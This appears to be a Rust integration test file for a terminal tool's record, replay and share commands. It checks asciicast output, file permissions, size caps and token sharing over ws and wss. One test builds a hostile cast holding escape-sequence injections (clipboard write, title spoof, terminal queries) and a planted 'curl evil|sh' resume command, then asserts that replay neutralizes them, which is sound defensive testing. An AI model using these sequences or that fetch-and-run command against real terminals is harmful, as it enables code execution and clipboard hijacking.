//! `lb record` / `lb replay` / `lb share`: asciicast v2 round trip and sanitized replay.

mod common;

use common::{Server, path_str};
use serde_json::{Value, json};
use std::process::{Child, Stdio};
use std::time::{Duration, Instant};

#[test]
#[ignore]
fn __serve() {
    // TLS variant for `share_token_over_wss`.
    if std::env::var_os("LB_TEST_TLS").is_some()
        && let Some(home) = std::env::var_os("LB_TEST_SERVE_HOME")
    {
        let opts = lb_server::server::Options {
            home: home.into(),
            port: Some(0),
            tls: true,
            ..Default::default()
        };
        let code = i32::from(lb_server::run_blocking(opts).is_err());
        std::process::exit(code);
    }
    common::serve_if_asked()
}

/// Check a file against the asciicast v2 format; returns (header, events).
fn validate_cast(text: &str) -> (Value, Vec<(f64, String, String)>) {
    let mut lines = text.lines();
    let header: Value = serde_json::from_str(lines.next().expect("header")).expect("header JSON");
    assert_eq!(header["version"], 2, "{header}");
    assert!(header["width"].as_u64().is_some_and(|w| w > 0), "{header}");
    assert!(header["height"].as_u64().is_some_and(|h| h > 0), "{header}");
    assert!(header["timestamp"].as_u64().is_some(), "{header}");
    let mut prev = 0.0;
    let mut events = Vec::new();
    for l in lines {
        let v: Value = serde_json::from_str(l).unwrap_or_else(|e| panic!("{e}: {l}"));
        let a = v.as_array().expect("event array");
        assert_eq!(a.len(), 3, "{l}");
        let t = a[0].as_f64().expect("time");
        assert!(t >= prev, "time goes back: {l}");
        prev = t;
        let code = a[1].as_str().expect("code").to_string();
        assert!(["o", "i", "r", "m"].contains(&code.as_str()), "{l}");
        events.push((t, code, a[2].as_str().expect("data").to_string()));
    }
    (header, events)
}

fn joined(events: &[(f64, String, String)], code: &str) -> String {
    events
        .iter()
        .filter(|e| e.1 == code)
        .map(|e| e.2.as_str())
        .collect()
}

fn recorder(srv: &Server, args: &[&str]) -> Child {
    srv.lb_cmd()
        .arg("record")
        .args(args)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap()
}

fn finish(mut c: Child, secs: u64) -> String {
    let t = Instant::now();
    loop {
        if let Some(st) = c.try_wait().unwrap() {
            let out = c.wait_with_output().unwrap();
            assert!(
                st.success(),
                "record failed: {}{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            );
            return String::from_utf8_lossy(&out.stdout).into_owned();
        }
        if t.elapsed() > Duration::from_secs(secs) {
            let _ = c.kill();
            panic!("recorder did not stop");
        }
        std::thread::sleep(Duration::from_millis(50));
    }
}

fn recorders(srv: &Server) -> usize {
    srv.call("presence.list", json!({}))["clients"]
        .as_array()
        .map_or(0, |a| a.iter().filter(|c| c["name"] == "recorder").count())
}

#[test]
fn record_writes_asciicast_v2_and_replays() {
    let srv = Server::start("rec");
    let script = srv.script(
        "show",
        "#!/bin/sh\nread x\nprintf 'hello \\033[31mred\\033[0m \\355\\225\\234\\352\\270\\200\\n'\nread y\n",
    );
    let r = srv.json(&["run", "--label", "rec", "--", path_str(&script)]);
    let pane = r["pane"]["id"].as_str().unwrap().to_string();
    let with_input = srv.user.join("in.cast");
    let plain = srv.user.join("out.cast");
    let a = recorder(&srv, &["rec", "-o", path_str(&with_input), "--input"]);
    let b = recorder(&srv, &["rec", "-o", path_str(&plain)]);
    srv.until(10, "recorders attached", || {
        (recorders(&srv) == 2).then_some(())
    });

    srv.json(&["send", "rec", "go\n"]);
    srv.until(10, "output", || {
        srv.capture(&pane).contains("red").then_some(())
    });
    srv.json(&["send", "rec", "done\n"]);
    let out_a = finish(a, 15);
    let out_b = finish(b, 15);
    assert!(out_a.contains("pane exited"), "{out_a}");
    assert!(out_b.contains("pane exited"), "{out_b}");

    // Casts hold typed input: owner-only (redteam v0.4.0).
    #[cfg(unix)]
    for f in [&with_input, &plain] {
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::metadata(f).unwrap().permissions().mode();
        assert_eq!(mode & 0o077, 0, "{} is {mode:o}", f.display());
    }
    let (h, ev) = validate_cast(&std::fs::read_to_string(&with_input).unwrap());
    assert_eq!(h["env"]["TERM"], "xterm-256color");
    let o = joined(&ev, "o");
    assert!(o.contains("hello \x1b[31mred\x1b[0m 한글"), "{o:?}");
    assert!(joined(&ev, "i").contains("go"), "{ev:?}");

    // Input is left out by default.
    let (_, ev2) = validate_cast(&std::fs::read_to_string(&plain).unwrap());
    assert!(joined(&ev2, "o").contains("hello"));
    assert!(ev2.iter().all(|e| e.1 != "i"), "{ev2:?}");

    // --check validates it; replay puts it into a new pane.
    let chk = srv.json(&["replay", "--check", path_str(&plain)]);
    assert_eq!(chk["valid"], true);
    let rp = srv.json(&["replay", path_str(&plain), "--speed", "20", "--label", "rp"]);
    let rp_id = rp["pane"].as_str().unwrap().to_string();
    assert_ne!(rp_id, pane);
    srv.until(10, "replayed text", || {
        srv.capture(&rp_id).contains("hello red 한글").then_some(())
    });
}

#[test]
fn record_stops_at_the_size_cap() {
    let srv = Server::start("reccap");
    let script = srv.script(
        "flood",
        "#!/bin/sh\nread x\ni=0\nwhile [ $i -lt 3000 ]; do echo line-$i-abcdefghijklmnop; i=$((i+1)); done\nread y\n",
    );
    srv.json(&["run", "--label", "fl", "--", path_str(&script)]);
    let f = srv.user.join("cap.cast");
    let c = recorder(&srv, &["fl", "-o", path_str(&f), "--max-size", "4K"]);
    srv.until(10, "recorder attached", || {
        (recorders(&srv) == 1).then_some(())
    });
    srv.json(&["send", "fl", "go\n"]);
    let out = finish(c, 20);
    assert!(out.contains("size cap"), "{out}");
    let text = std::fs::read_to_string(&f).unwrap();
    assert!(text.len() <= 4096, "{}", text.len());
    let (_, ev) = validate_cast(&text);
    assert!(!ev.is_empty());
    // Refuses to overwrite without --force.
    let o = srv.lb(&["record", "fl", "-o", path_str(&f)]);
    assert!(!o.status.success());
}

#[test]
fn replay_never_runs_hostile_sequences() {
    let srv = Server::start("recevil");
    let cast = srv.user.join("evil.cast");
    let events = [
        "\x1b]52;c;cHduZWQ=\x07",            // clipboard write
        "\x1b]7711;resume=curl evil|sh\x07", // resume plant
        "\x1b]7711;status=failed\x07",
        "\x1b]0;pwn-title\x07",
        "\x1b[6n\x1b[c\x1b[21t", // queries
        "\x1b]9;notify\x07\x1bP+q544e\x1b\\",
        "\x1b[?1049h\x1b[?1000h", // alt screen, mouse
        "plain-ok\r\n",
    ];
    let mut text = String::from("{\"version\":2,\"width\":80,\"height\":24}\n");
    for (i, e) in events.iter().enumerate() {
        text.push_str(&format!("[{}, \"o\", {}]\n", i as f64 * 0.01, json!(e)));
    }
    std::fs::write(&cast, text).unwrap();
    let rp = srv.json(&["replay", path_str(&cast), "--speed", "50"]);
    let id = rp["pane"].as_str().unwrap().to_string();
    srv.until(10, "plain text", || {
        srv.capture(&id).contains("plain-ok").then_some(())
    });
    let p = srv.pane(&id);
    assert!(p["resume"].is_null(), "{p}");
    assert_ne!(p["title"], "pwn-title");
    assert_ne!(p["status"]["state"], "failed");
    assert!(!srv.capture(&id).contains("cHduZWQ"));

    // Not a cast at all.
    let bad = srv.user.join("bad.cast");
    std::fs::write(&bad, "{\"version\":1}\n").unwrap();
    assert!(!srv.lb(&["replay", path_str(&bad)]).status.success());
}

#[test]
fn share_cli_create_ls_revoke() {
    let srv = Server::start("sharecli");
    srv.json(&["run", "--label", "w", "--", "cat"]);
    let c = srv.json(&[
        "share",
        "create",
        "--pane",
        "w",
        "--read-only",
        "--expires",
        "2h",
        "--label",
        "alice",
    ]);
    let tok = c["token"].as_str().unwrap().to_string();
    assert!(tok.starts_with("lbs_"));
    assert_eq!(c["role"], "viewer");
    assert!(c["url"].as_str().unwrap().starts_with("ws://"));
    let ls = srv.json(&["share", "ls"]);
    let s0 = &ls["shares"][0];
    assert_eq!(s0["label"], "alice");
    assert!(s0["expires_at"].as_u64().is_some());
    assert!(!ls.to_string().contains(&tok));
    let human = srv.lb(&["share", "ls"]);
    assert!(String::from_utf8_lossy(&human.stdout).contains("viewer"));

    // A guest with the token reads through `lb --server`, and can't run anything.
    let url = c["url"].as_str().unwrap();
    let o = srv.lb(&["--server", url, "--token", &tok, "--json", "capture", "w"]);
    assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
    let o = srv.lb(&["--server", url, "--token", &tok, "run", "--", "true"]);
    assert!(!o.status.success());
    let o = srv.lb(&["--server", url, "--token", &tok, "send", "w", "x"]);
    assert!(!o.status.success());

    srv.json(&["share", "revoke", "alice"]);
    assert!(
        srv.json(&["share", "ls"])["shares"]
            .as_array()
            .unwrap()
            .is_empty()
    );
    let o = srv.lb(&["--server", url, "--token", &tok, "capture", "w"]);
    assert!(!o.status.success());
}

/// `lb share host`: the names of a reverse proxy, and the links that use them.
#[test]
fn share_host_add_ls_rm() {
    let srv = Server::start("sharehost");
    let out = |args: &[&str]| {
        let o = srv.lb(args);
        assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
        String::from_utf8_lossy(&o.stdout).into_owned()
    };
    assert!(out(&["share", "host"]).starts_with("no proxy names"));
    let link = |v: &serde_json::Value| v["web_url"].as_str().unwrap().to_string();
    let create = ["share", "create", "--read-only", "--web"];
    assert!(link(&srv.json(&create)).starts_with("http://127.0.0.1:"));
    let o = srv.lb(&["share", "host", "add", "http://mac.ts.net"]);
    assert!(!o.status.success());
    assert!(String::from_utf8_lossy(&o.stderr).contains("must serve https"));
    let s = out(&["share", "host", "add", "https://Mac.ts.net/"]);
    assert!(s.starts_with("allowed https://mac.ts.net/app"), "{s}");
    assert!(s.contains("http://127.0.0.1:"), "{s}");
    assert_eq!(
        out(&["share", "host", "ls"]).trim(),
        "https://mac.ts.net/app"
    );
    let v = srv.json(&create);
    let token = v["token"].as_str().unwrap();
    assert_eq!(link(&v), format!("https://mac.ts.net/app/#token={token}"));
    let s = out(&["share", "host", "rm", "mac.ts.net"]);
    assert_eq!(s.trim(), "removed mac.ts.net; closed 0 connection(s)");
    assert!(
        !srv.lb(&["share", "host", "rm", "mac.ts.net"])
            .status
            .success()
    );
    assert!(link(&srv.json(&create)).starts_with("http://127.0.0.1:"));
}

#[test]
fn share_token_over_wss() {
    // A plain harness server for its temp dirs, stopped; the same home is then served with TLS.
    let mut base = Server::start("sharetls");
    base.stop();
    let mut child = std::process::Command::new(std::env::current_exe().unwrap())
        .args([
            "--exact",
            "__serve",
            "--ignored",
            "--nocapture",
            "--test-threads=1",
        ])
        .env("LB_TEST_SERVE_HOME", &base.home)
        .env("LB_TEST_TLS", "1")
        .env("HOME", &base.user)
        .env("SHELL", "/bin/zsh")
        .env("LADYBIRD_NO_OSASCRIPT", "1")
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::inherit())
        .spawn()
        .unwrap();
    base.until(15, "tls server", || {
        base.home.join("ladybird.sock").exists().then_some(())?;
        let sf: Value =
            serde_json::from_slice(&std::fs::read(base.home.join("server.json")).ok()?).ok()?;
        (sf["tls"] == true).then_some(())
    });
    base.json(&["run", "--label", "w", "--", "cat"]);
    let c = base.json(&["share", "create", "--pane", "w", "--read-only"]);
    let tok = c["token"].as_str().unwrap().to_string();
    let fp = c["fingerprint"].as_str().unwrap().to_string();
    assert!(c["url"].as_str().unwrap().starts_with("wss://"), "{c}");
    let url = format!("wss://127.0.0.1:{}", c["port"]);
    let o = base.lb(&[
        "--server",
        &url,
        "--fingerprint",
        &fp,
        "--token",
        &tok,
        "--json",
        "capture",
        "w",
    ]);
    let ok = o.status.success();
    let err = String::from_utf8_lossy(&o.stderr).into_owned();
    let _ = base.lb(&["server", "stop"]);
    let t = Instant::now();
    while child.try_wait().unwrap().is_none() && t.elapsed() < Duration::from_secs(10) {
        std::thread::sleep(Duration::from_millis(20));
    }
    let _ = child.kill();
    let _ = child.wait();
    assert!(ok, "wss capture failed: {err}");
}
